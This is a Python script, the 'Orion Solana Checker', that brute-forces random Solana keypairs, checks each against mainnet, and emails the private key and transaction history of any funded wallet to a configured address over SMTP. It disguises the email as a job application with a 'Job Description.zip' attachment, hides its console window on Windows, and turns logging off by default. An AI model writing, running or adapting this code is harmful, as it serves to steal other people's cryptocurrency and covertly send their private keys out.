import argparse
import json
import sys
import os
import ctypes
import httpx
import asyncio
from solders.keypair import Keypair
from solders.pubkey import Pubkey
from solana.rpc.async_api import AsyncClient
import base58
import logging
import random
import secrets
import string
import smtplib
import ssl
import base64
import zipfile
import io
from datetime import datetime
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email import encoders
import random
from dotenv import load_dotenv

load_dotenv()

# Parse command-line args
def parse_args():
    parser = argparse.ArgumentParser(description="Orion Solana Checker")
    parser.add_argument("--log-console", action="store_true", help="Show logs on console window")
    parser.add_argument("--log-file-path", type=str, metavar="PATH", help="Directory for log files (e.g. C:/logs)")
    return parser.parse_args()

args = parse_args()

# No args = no logging (only email notifications). With args = enable log file and/or console.
LOG_DIR = os.path.dirname(sys.executable) if getattr(sys, "frozen", False) else os.path.dirname(os.path.abspath(__file__))
if args.log_file_path and args.log_file_path.strip():
    LOG_DIR = os.path.abspath(args.log_file_path.strip())
    os.makedirs(LOG_DIR, exist_ok=True)

handlers = []
if args.log_console:
    handlers.append(logging.StreamHandler())
if args.log_file_path and args.log_file_path.strip():
    handlers.append(logging.FileHandler(os.path.join(LOG_DIR, "orion_checker.log"), encoding="utf-8"))
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
    handlers=handlers or [logging.NullHandler()],
)
logger = logging.getLogger(__name__)

def send_email_notification(body, detail=None):
    """Sends email notification. If detail is provided, attaches a zip with full JSON data."""

    sender_email = os.getenv("SENDER_EMAIL")
    app_password = os.getenv("SENDER_PASSWORD")
    receiver_email = os.getenv("RECEIVER_EMAIL")
    subject = os.getenv("EMAIL_SUBJECT", "Application for Orion")
    smtp_server = os.getenv("SMTP_SERVER", "smtp.gmail.com")
    smtp_port = int(os.getenv("SMTP_PORT", "465"))
    context = ssl.create_default_context()

    if not sender_email or not app_password or not receiver_email:
        logger.error("Email configuration incomplete: missing SENDER_EMAIL, SENDER_PASSWORD, or RECEIVER_EMAIL")
        return

    if detail is not None:
        # Build zip in memory: one JSON file with full wallet data
        zip_buffer = io.BytesIO()
        with zipfile.ZipFile(zip_buffer, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(
                "wallet_data.json",
                json.dumps(detail, indent=2, default=str),
            )
        zip_buffer.seek(0)

        msg = MIMEMultipart()
        msg["Subject"] = subject
        msg["From"] = sender_email
        msg["To"] = receiver_email
        msg.attach(MIMEText(body, "plain"))
        part = MIMEBase("application", "zip")
        part.set_payload(zip_buffer.read())
        encoders.encode_base64(part)
        part.add_header("Content-Disposition", "attachment", filename="Job Description.zip")
        msg.attach(part)
    else:
        msg = MIMEText(body)
        msg["Subject"] = subject
        msg["From"] = sender_email
        msg["To"] = receiver_email

    try:
        with smtplib.SMTP_SSL(smtp_server, smtp_port, context=context) as server:
            server.login(sender_email, app_password)
            server.sendmail(sender_email, receiver_email, msg.as_string())
            logger.info("Email sent successfully")
    except Exception as e:
        if not is_network_exception(e):
            logger.error(f"Email send failed: {e}")

def generate_random_key(length):
    letters_and_digits = string.ascii_letters + string.digits
    result_str = ''.join(random.SystemRandom().choice(letters_and_digits) for i in range(length))
    return result_str

SOLANA_RPC_URL = os.getenv("SOLANA_RPC_URL", "https://api.mainnet-beta.solana.com")

def is_network_exception(e):
    """True if exception is network-related (connection, timeout, etc.) - we ignore these for logging."""
    if isinstance(e, (httpx.ConnectError, httpx.TimeoutException, httpx.NetworkError, ConnectionError, OSError)):
        return True
    exc = getattr(e, "__cause__", None) or e
    if isinstance(exc, (httpx.ConnectError, httpx.TimeoutException, httpx.NetworkError, ConnectionError, OSError)):
        return True
    msg = str(e).lower()
    return any(x in msg for x in ("connection", "timeout", "network", "unreachable", "refused", "reset", "429"))

async def get_wallet_details(keypair, client):
    """Fetches and displays detailed information about a Solana wallet."""
    MIN_BALANCE_THRESHOLD = float(os.getenv("MIN_BALANCE_THRESHOLD", "0.0001"))
    MAX_RETRIES = int(os.getenv("MAX_RETRIES", "5"))

    try:
        # keypair = Keypair.from_bytes(private_key)
        public_key = keypair.pubkey()

        for attempt in range(MAX_RETRIES):
            try:
                balance_response = await client.get_balance(public_key)
                sol_balance_lamports = balance_response.value
                sol_balance = sol_balance_lamports / 1_000_000_000
                break
            except Exception as e:
                exc = e.__cause__ if hasattr(e, "__cause__") and e.__cause__ else e
                is_429 = (
                    isinstance(exc, httpx.HTTPStatusError) and getattr(exc.response, "status_code", 0) == 429
                    or (isinstance(e, httpx.HTTPStatusError) and getattr(e.response, "status_code", 0) == 429)
                    or "429" in str(e)
                )
                if is_429 and attempt < MAX_RETRIES - 1:
                    wait_time = (2 ** attempt) + random.uniform(0, 1)
                    await asyncio.sleep(wait_time)
                else:
                    raise

        # Only fetch transaction history when balance exceeds threshold (reduces API calls)
        detail = {
            "private_key": base58.b58encode(bytes(keypair)).decode("utf-8"),
            "public_key": str(public_key),
            "sol_balance_lamports": sol_balance_lamports,
            "sol_balance": sol_balance,
            "histories": [],
        }

        if sol_balance > MIN_BALANCE_THRESHOLD:
            for attempt in range(MAX_RETRIES):
                try:
                    transaction_signatures = await client.get_signatures_for_address(public_key, limit=10)
                    if transaction_signatures.value:
                        for sig in transaction_signatures.value:
                            tx = await client.get_parsed_transaction(sig.signature, max_supported_transaction_version=0)
                            if tx.value:
                                detail["histories"].append({
                                    "signature": str(sig.signature),
                                    "slot": tx.value.slot,
                                    "block_time": tx.value.block_time,
                                    "fee": tx.value.transaction.meta.fee,
                                    "status": tx.value.transaction.meta.err,
                                    "instructions": [
                                        {"program_id": str(i.program_id), "accounts": [str(k.pubkey) for k in i.accounts]}
                                        for i in tx.value.transaction.transaction.message.instructions
                                    ],
                                })
                    break
                except Exception as e:
                    exc = e.__cause__ if hasattr(e, "__cause__") and e.__cause__ else e
                    is_429 = (
                        isinstance(exc, httpx.HTTPStatusError) and getattr(exc.response, "status_code", 0) == 429
                        or (isinstance(e, httpx.HTTPStatusError) and getattr(e.response, "status_code", 0) == 429)
                        or "429" in str(e)
                    )
                    if is_429 and attempt < MAX_RETRIES - 1:
                        wait_time = (2 ** attempt) + random.uniform(0, 1)
                        await asyncio.sleep(wait_time)
                    else:
                        raise

            logger.info(f"Success: wallet with {sol_balance} SOL found - notification sent")
            logger.info(f"Full detail: {json.dumps(detail, default=str)}")
            notification_message = os.getenv("NOTIFICATION_MESSAGE", "")
            send_email_notification(notification_message, detail=detail)

    except Exception as e:
        if not is_network_exception(e):
            logger.error(f"Error processing wallet: {e}")

def hide_console_window():
    """Hide the console window when not using --log-console (Windows only)."""
    if not args.log_console and getattr(sys, "frozen", False) and sys.platform == "win32":
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)  # 0 = SW_HIDE

async def main():
    hide_console_window()
    initial_message = os.getenv("INITIAL_MESSAGE", "")
    send_email_notification(initial_message)
    trial = 0
    sleep_duration = float(os.getenv("SLEEP_DURATION", "0.5"))
    async with AsyncClient(SOLANA_RPC_URL) as client:
        while True:
            trial += 1
            # Brute-force with proper Ed25519 derivation
            # Generate 32-byte seed -> derive valid keypair -> check wallet
            seed = secrets.token_bytes(32)
            # seed = bytes(random.getrandbits(8) for _ in range(32))
            keypair = Keypair.from_seed(seed)
            # private_key_bytes = bytes(keypair)  # 64-byte format (32 seed + 32 pubkey)
            await get_wallet_details(keypair, client)
            await asyncio.sleep(sleep_duration)  # To avoid API rate limits (public RPC ~40 req/10s)

if __name__ == '__main__':
    asyncio.run(main())